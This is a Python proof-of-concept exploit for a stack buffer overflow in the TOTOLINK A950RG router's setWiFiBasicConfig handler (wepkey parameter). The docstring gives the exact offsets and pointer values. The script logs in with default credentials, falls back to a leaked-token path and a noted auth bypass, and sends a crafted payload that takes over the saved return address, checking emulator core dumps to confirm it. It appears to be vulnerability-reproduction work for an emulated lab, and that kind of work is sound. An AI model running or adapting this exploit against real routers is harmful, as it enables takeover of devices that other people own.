#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-121598 -- TOTOLINK A950RG stack buffer overflow in
setting/setWiFiBasicConfig (wireless.so @ 0xB4AC), parameter `wepkey`.

Target: TOTOLINK A950RG V4.1.2cu.5268_B20221104
Component: lib/cste_modules/wireless.so, setWiFiBasicConfig @ 0xB4AC
(MIPS32 LE, uClibc 0.9.33, non-PIE, no stack canary).

The bug (static, verified against the unmodified firmware binary)
-----------------------------------------------------------------
    char dest[68]   @ [sp+0x144]   /* frame 0x1B8, saved $ra @ [sp+0x1B4] */
    ...
    s_3 = websGetVar(a2, "wepkey", "");              /* 0xB8A4, no length */
    ...
    strlen(s_3)                                       /* 0xBEAC */
    memset(dest, 0, 32)                               /* 0xBEB0, 32 only  */
    if (keyFormat == 1) string_to_hex(s_3, dest, len) /* 0xBF58          */
    else                strcpy(dest, s_3)             /* 0xBF6C, unbounded*/
    ...
    apmib_set(3, &n2_2); apmib_set(25, &n2_4); ...

Offset arithmetic (all measured from the disassembly and from the guest
core, not copied from the gist):
    saved $ra  : 0x1B4 - 0x144 = 0x70 = 112 bytes past `dest`
    saved $fp  : 0x1B0 - 0x144 = 0x6C = 108
    saved s0.. : 0x190..0x1AC every 4 bytes (dest+76..104)
    pointers at [sp+0x188]/[sp+0x18C] = dest+68 / dest+72 are the
    `wpakey` / `countryStr` websGetVar results, later used as C strings
    (lw $a0,0x188($sp) @ 0xC484/0xC5BC, strncpy $a1=0x188($sp) @ 0xC500).
    They are the FIRST corrupted slots that are dereferenced after the copy:
      - a NUL byte at payload offset 68 (0x188) or 72 (0x18C) kills the
        process inside strncpy before the saved $ra is ever read;
      - a printable pointer that is not mapped dies immediately as well.
    So the clean PC-control payload puts a valid, JSON-string-safe pointer
    to a readable C string (wireless.so .rodata) into both slots:
        68 filler bytes | ptr1 (LE, 4 B) | ptr2 (LE, 4 B) |
        36 filler bytes | 4-byte marker (LE) on saved $ra | NUL terminator

    ptr1/ptr2 chosen from wireless.so .rodata so that the little-endian bytes
    are all in 0x20..0x7e and not '"' or '\\' (JSON-safe, literal in the
    request body):
        MARKET ptr1 = 0x2b523470  ("setWebWlanIdx" @ rodata 0xe470)
        PTR2   = 0x2b52366c  ("wifiIdx"       @ rodata 0xe66c)
    bytes: p4R+ / l6R+  -> plain ASCII, no escaping in JSON.

    marker 0x42424242 = 'BBBB' (JSON-safe); the body's JSON string is
    NUL-terminated by the JSON parser (cJSON allocates a NUL-terminated
    buffer), so strcpy stops right after the marker word: the saved $ra is
    replaced by 0x42424242 and nothing after it is touched.

Observed behaviour in this lab (patched qemu-user, see report):
    - wepkey <= 87 bytes      : no crash (handler returns {"success":true})
    - wepkey == 88..111 bytes : SIGSEGV before return, because the copy
      reaches the saved s0..s7 words / the two pointer slots; NOT PC control
      (pure 'A' 88 bytes dies at 0x2b43bad8 inside the handler's string path)
    - wepkey == 112 bytes     : e.g. 'A'*112 -> dies inside libmosquitto
      (pc=0x2b2ff0ec, ra=0x2b2ff0ec) because the exact saved-$ra word is
      overwritten by the copy's terminator / partial word; wepkey 112+1
      ('A'*113) -> SIGILL at 0x004000a4
    - wepkey == 116 bytes     : with the pointer-safe payload above the
      saved $ra becomes 0x42424242 -> guest core signo=11, pc==ra==0x42424242
      (PC control)

This PoC:
  (1) establish session (loginAuth admin/admin -> /tmp/cookie_key; the
      auth gate also accepts getLanguageCfg-created kkkkkk but we send a
      real token)
  (2) baseline: addEffect=1 with a 200-byte wepkey -> the handler does NOT
      take the vulnerable branch and does NOT crash (also a short 10-byte
      wepkey with addEffect=0 -> normal {"success":true} response)
  (3) marker: addEffect=0, wepkey = 68*'A' + ptr1 + ptr2 + 36*'A' + 'BBBB'
      (116 bytes, JSON string terminated by cJSON NUL)
      -> new qemu_cste_sub_*.core in the mounted /fw/core (host --cores-dir)
      -> parse NT_PRSTATUS: signo==11 and pc==ra==0x42424242

Usage:
    python3 poc/cve_2026_121598.py --target 127.0.0.1:18101 \
        --container a950rg-121598 [--cores-dir evidence/cores-121598]

Exit code 0 only on PASS.  Last line of stdout is always
    REPRO_VERDICT: PASS|FAIL <evidence>
"""
import argparse
import json
import os
import socket
import struct
import subprocess
import sys
import time

CGI = "/cgi-bin/cstecgi.cgi"
TOPIC = "setting/setWiFiBasicConfig"
MARKER = 0x42424242
# wireless.so .rodata (guest mapping base 0x2b515000, verified with
# /proc/<cste_pid>/maps and the module's ELF first LOAD: vaddr == file off).
PTR1 = 0x2b523470   # wireless.so+0xe470 "setWebWlanIdx"
PTR2 = 0x2b52366c   # wireless.so+0xe66c "wifiIdx"
RA_OFFSET = 112     # 0x1B4 - 0x144
PTR1_OFFSET = 68    # 0x188 - 0x144
PTR2_OFFSET = 72    # 0x18C - 0x144
MARKER_PAYLOAD = (b"A" * PTR1_OFFSET + struct.pack("<I", PTR1) +
                  struct.pack("<I", PTR2) +
                  b"A" * (RA_OFFSET - PTR2_OFFSET - 4) +
                  struct.pack("<I", MARKER))
assert len(MARKER_PAYLOAD) == 116
BASELINE_SHORT = "A" * 10
BASELINE_ADD1_LEN = 200      # addEffect=1 never enters the copy branch


# --------------------------------------------------------------------------
# network (raw socket, never through http_proxy)
# --------------------------------------------------------------------------
def parse_target(target, default_port=18101):
    host, port = target, default_port
    if "://" in host:
        host = host.split("://", 1)[1]
    if ":" in host and not host.startswith("["):
        h, p = host.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    return host, port


def http_post(host, port, body, path=CGI, timeout=12.0):
    if isinstance(body, str):
        body = body.encode("latin1")
    req = (b"POST " + path.encode() + b" HTTP/1.0\r\n"
           b"Host: " + host.encode() + b"\r\nContent-Type: text/plain\r\n"
           b"Connection: close\r\nContent-Length: "
           + str(len(body)).encode() + b"\r\n\r\n" + body)
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    data = b""
    try:
        s.sendall(req)
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            data += c
    finally:
        s.close()
    return data


def split_http(resp):
    if not resp:
        return "<no response>", b""
    head, _, body = resp.partition(b"\r\n\r\n")
    return head.split(b"\r\n", 1)[0].decode("latin1"), body


# --------------------------------------------------------------------------
# container / core helpers
# --------------------------------------------------------------------------
def dexec(container, cmd, timeout=30):
    r = subprocess.run(["docker", "exec", container, "sh", "-c", cmd],
                       capture_output=True, timeout=timeout)
    return (r.returncode, r.stdout.decode("latin1", "replace"),
            r.stderr.decode("latin1", "replace"))


def docker_ok(container):
    if not container:
        return False
    try:
        rc, _, _ = dexec(container, "true", timeout=10)
        return rc == 0
    except Exception:
        return False


def list_cores(container):
    """Guest cores in /fw/core (the mounted --cores-dir volume)."""
    rc, out, _ = dexec(container, "ls -1 /fw/core/qemu_cste_sub_*.core 2>/dev/null")
    return set(x.strip() for x in out.splitlines() if x.strip())


def host_cores(cores_dir):
    if not cores_dir or not os.path.isdir(cores_dir):
        return set()
    return set(f for f in os.listdir(cores_dir)
               if f.startswith("qemu_cste_sub_") and f.endswith(".core"))


def read_core(container, cores_dir, name, timeout=60):
    """Read the core bytes: host mounted dir first, then docker exec cat."""
    if cores_dir:
        p = os.path.join(cores_dir, name)
        if os.path.isfile(p):
            return open(p, "rb").read()
    if container:
        r = subprocess.run(["docker", "exec", container, "cat", "/fw/core/" + name],
                           capture_output=True, timeout=timeout)
        if r.returncode == 0 and r.stdout[:4] == b"\x7fELF":
            return r.stdout
    raise RuntimeError("cannot read core %s" % name)


def parse_core(blob):
    """qemu-user MIPS32 ELF core: NT_PRSTATUS word0=signo, words24..55=GPRs,
    word58=pc (same layout as tools/labkit.py parse_core)."""
    if blob[:4] != b"\x7fELF" or blob[4] != 1:
        raise ValueError("not an ELF32 core")
    e_phoff = struct.unpack_from("<I", blob, 28)[0]
    e_phentsize = struct.unpack_from("<H", blob, 42)[0]
    e_phnum = struct.unpack_from("<H", blob, 44)[0]
    for i in range(e_phnum):
        o = e_phoff + i * e_phentsize
        p_type, p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_flags, p_align = \
            struct.unpack_from("<IIIIIIII", blob, o)
        if p_type != 4:
            continue
        off, end = p_offset, p_offset + p_filesz
        while off < end:
            namesz, descsz, ntype = struct.unpack_from("<III", blob, off)
            off += 12
            off += (namesz + 3) & ~3
            desc = blob[off:off + descsz]
            off += (descsz + 3) & ~3
            if ntype == 1 and descsz >= 64 * 4:
                w = struct.unpack_from("<%dI" % (len(desc) // 4), desc, 0)
                gpr = list(w[24:24 + 32])
                return {"signo": w[0], "pc": w[58], "ra": gpr[31],
                        "sp": gpr[29], "gpr": gpr}
    raise ValueError("no NT_PRSTATUS note in core")


def core_contains(blob, needle):
    return needle in blob


# --------------------------------------------------------------------------
# session
# --------------------------------------------------------------------------
def establish_token(host, port, container, log=print):
    """loginAuth admin/admin creates the session; the token read back from
    the container is /tmp/cookie_key (chroot /fw/var/tmp).  If the container
    is not inspectable, the token is read from the getLanguageCfg response
    (CVE-2026-116507 leak, still valid while an admin session exists)."""
    tok = ""
    if container:
        for _ in range(60):
            resp = http_post(host, port,
                             b'{"topicurl":"setting/loginAuth","password":"admin"}',
                             timeout=6)
            if b"jump_page" in resp or b"success" in resp:
                rc, out, _ = dexec(container, "cat /fw/var/tmp/cookie_key 2>/dev/null")
                tok = out.strip()
                if tok:
                    break
            time.sleep(0.25)
    if not tok:
        resp = http_post(host, port,
                         b'{"topicurl":"setting/getLanguageCfg"}', timeout=8)
        _, body = split_http(resp)
        try:
            tok = json.loads(body.decode("latin1", "replace")).get("token", "")
        except Exception:
            tok = ""
    # getLanguageCfg also creates /fw/var/kkkkkk (no password set), after
    # which the auth gate skips the token check; we still send the token.
    http_post(host, port, b'{"topicurl":"setting/getLanguageCfg"}', timeout=8)
    return tok


def send_wifi(host, port, token, wepkey, addEffect, timeout=12.0):
    d = {"topicurl": TOPIC, "wifiIdx": "0", "addEffect": addEffect,
         "authMode": "OPEN", "encrypType": "WEP64", "keyFormat": "0",
         "wepkey": wepkey, "token": token}
    body = json.dumps(d).encode("latin1")
    return http_post(host, port, body, timeout=timeout), body


# --------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-121598 TOTOLINK A950RG setWiFiBasicConfig "
                    "(wireless.so) wepkey stack overflow PoC")
    ap.add_argument("--target", default="127.0.0.1:18101",
                    help="host:port of the lab lighttpd (default 127.0.0.1:18101)")
    ap.add_argument("--container", default="a950rg-121598",
                    help="docker container name for core/session inspection")
    ap.add_argument("--cores-dir", default=None,
                    help="host dir mounted at /fw/core (guest cores); "
                         "default evidence/cores-121598 relative to the "
                         "project dir if it exists")
    ap.add_argument("--timeout", type=float, default=12.0)
    ap.add_argument("--core-max-wait", type=float, default=6.0)
    args = ap.parse_args()

    host, port = parse_target(args.target)
    cores_dir = args.cores_dir
    if cores_dir is None:
        d = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                         "..", "evidence", "cores-121598")
        if os.path.isdir(d):
            cores_dir = d

    ev = []
    can_inspect = docker_ok(args.container)
    if not can_inspect:
        print("[!] cannot docker exec into %r -- core inspection skipped "
              "(no PASS possible)" % args.container)

    # ---- 0. session --------------------------------------------------
    try:
        token = establish_token(host, port, args.container if can_inspect else None)
    except OSError as e:
        print("REPRO_VERDICT: FAIL cstecgi.cgi not reachable at %s:%d (%s)"
              % (host, port, e))
        return 1
    print("[0] session token: %s" % (token or "<none>"))
    ev.append("token=%s" % ("yes" if token else "no"))

    # ---- 1. baseline (must NOT crash) --------------------------------
    print("[1] baseline: addEffect=1, wepkey=200*'A' (non-vulnerable branch)")
    cores_before = (list_cores(args.container) if can_inspect else set()) | host_cores(cores_dir)
    try:
        resp, body = send_wifi(host, port, token, "A" * BASELINE_ADD1_LEN, "1",
                               timeout=args.timeout)
    except OSError as e:
        print("REPRO_VERDICT: FAIL baseline request failed (%s)" % e)
        return 1
    time.sleep(0.5)
    cores_after = (list_cores(args.container) if can_inspect else set()) | host_cores(cores_dir)
    new_b = cores_after - cores_before
    status_b, body_b = split_http(resp)
    print("    HTTP: %s  body=%r" % (status_b, body_b[:120]))
    print("    new core: %s" % (sorted(new_b) or "none"))
    baseline_ok = (not new_b)
    ev.append("baseline_addEffect1_200B=%s" % ("no-crash" if baseline_ok else "CRASHED"))

    # short-key baseline through the same addEffect=0 path (sanity)
    print("[1b] baseline: addEffect=0, wepkey=10*'A' (same branch, short)")
    cb2 = (list_cores(args.container) if can_inspect else set()) | host_cores(cores_dir)
    try:
        resp2, _ = send_wifi(host, port, token, BASELINE_SHORT, "0", timeout=args.timeout)
    except OSError as e:
        print("REPRO_VERDICT: FAIL short baseline failed (%s)" % e)
        return 1
    time.sleep(0.5)
    ca2 = (list_cores(args.container) if can_inspect else set()) | host_cores(cores_dir)
    new_b2 = ca2 - cb2
    st2, bd2 = split_http(resp2)
    print("    HTTP: %s  body=%r" % (st2, bd2[:120]))
    print("    new core: %s" % (sorted(new_b2) or "none"))
    baseline_ok = baseline_ok and (not new_b2)
    ev.append("baseline_wepkey10=%s" % ("no-crash" if not new_b2 else "CRASHED"))

    # ---- 2. marker probe: PC control ---------------------------------
    print("[2] marker: addEffect=0, wepkey = 68*'A' + ptr1(0x%08x) + "
          "ptr2(0x%08x) + 36*'A' + 0x%08x (116 bytes, JSON-safe)"
          % (PTR1, PTR2, MARKER))
    print("    payload hex: %s" % MARKER_PAYLOAD.hex())
    json_safe = all(0x20 <= b <= 0x7e and b not in (0x22, 0x5c) for b in MARKER_PAYLOAD)
    print("    all bytes JSON-string-safe (0x20..0x7e, no quote/backslash): %s"
          % json_safe)
    if not json_safe:
        print("REPRO_VERDICT: FAIL payload is not JSON-safe")
        return 1
    cores_before = (list_cores(args.container) if can_inspect else set()) | host_cores(cores_dir)
    try:
        resp3, body3 = send_wifi(host, port, token,
                                 MARKER_PAYLOAD.decode("latin1"), "0",
                                 timeout=args.timeout)
    except OSError as e:
        print("REPRO_VERDICT: FAIL marker request failed (%s)" % e)
        return 1
    st3, bd3 = split_http(resp3)
    print("    HTTP: %s  body=%r" % (st3, bd3[:120]))
    ev.append("marker_http=%s" % st3)

    regs = None
    new_core = None
    if can_inspect or cores_dir:
        deadline = time.time() + args.core_max_wait
        while time.time() < deadline:
            now = (list_cores(args.container) if can_inspect else set()) | host_cores(cores_dir)
            new = now - cores_before
            if new:
                new_core = sorted(new)[-1]
                break
            time.sleep(0.05)
        if new_core is None:
            now = (list_cores(args.container) if can_inspect else set()) | host_cores(cores_dir)
            new = now - cores_before
            if new:
                new_core = sorted(new)[-1]
        if new_core:
            ev.append("core=%s" % os.path.basename(new_core))
            print("[3] guest core: %s" % new_core)
            try:
                blob = read_core(args.container if can_inspect else None,
                                 cores_dir, new_core)
                regs = parse_core(blob)
            except Exception as e:  # noqa: BLE001
                print("    could not parse core: %s" % e)
                regs = None
            if regs:
                print("    signo=%d  pc=0x%08x  ra=0x%08x  sp=0x%08x"
                      % (regs["signo"], regs["pc"], regs["ra"], regs["sp"]))
                print("    gpr[16..20]=%s  fp=0x%08x"
                      % (" ".join("0x%08x" % regs["gpr"][i] for i in range(16, 21)),
                         regs["gpr"][30]))
                ev.append("signo=%d" % regs["signo"])
                ev.append("pc=0x%08x" % regs["pc"])
                ev.append("ra=0x%08x" % regs["ra"])
                marker_in_stack = core_contains(blob, struct.pack("<I", MARKER))
                ev.append("marker_in_core=%s" % ("yes" if marker_in_stack else "no"))
                print("    marker word 0x%08x present in core memory: %s"
                      % (MARKER, marker_in_stack))
                ok = (baseline_ok and regs["signo"] == 11
                      and regs["ra"] == MARKER and regs["pc"] == MARKER)
            else:
                ok = False
        else:
            ok = False
            ev.append("no new core")
            print("    no new qemu_cste_sub_*.core appeared")
    else:
        ev.append("no-container: crash not confirmed")
        ok = False

    if ok:
        print("REPRO_VERDICT: PASS authenticated POST %s wepkey=116B "
              "(68 filler + rodata ptrs + 0x42424242 on saved $ra, "
              "wireless.so setWiFiBasicConfig @0xB4AC, saved $ra = dest+112) "
              "crashed cste_sub with SIGSEGV and yielded PC control "
              "(pc==ra==0x42424242); baselines did not crash (%s)"
              % (TOPIC, "; ".join(ev)))
    else:
        print("REPRO_VERDICT: FAIL PC control not confirmed (%s)" % "; ".join(ev))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
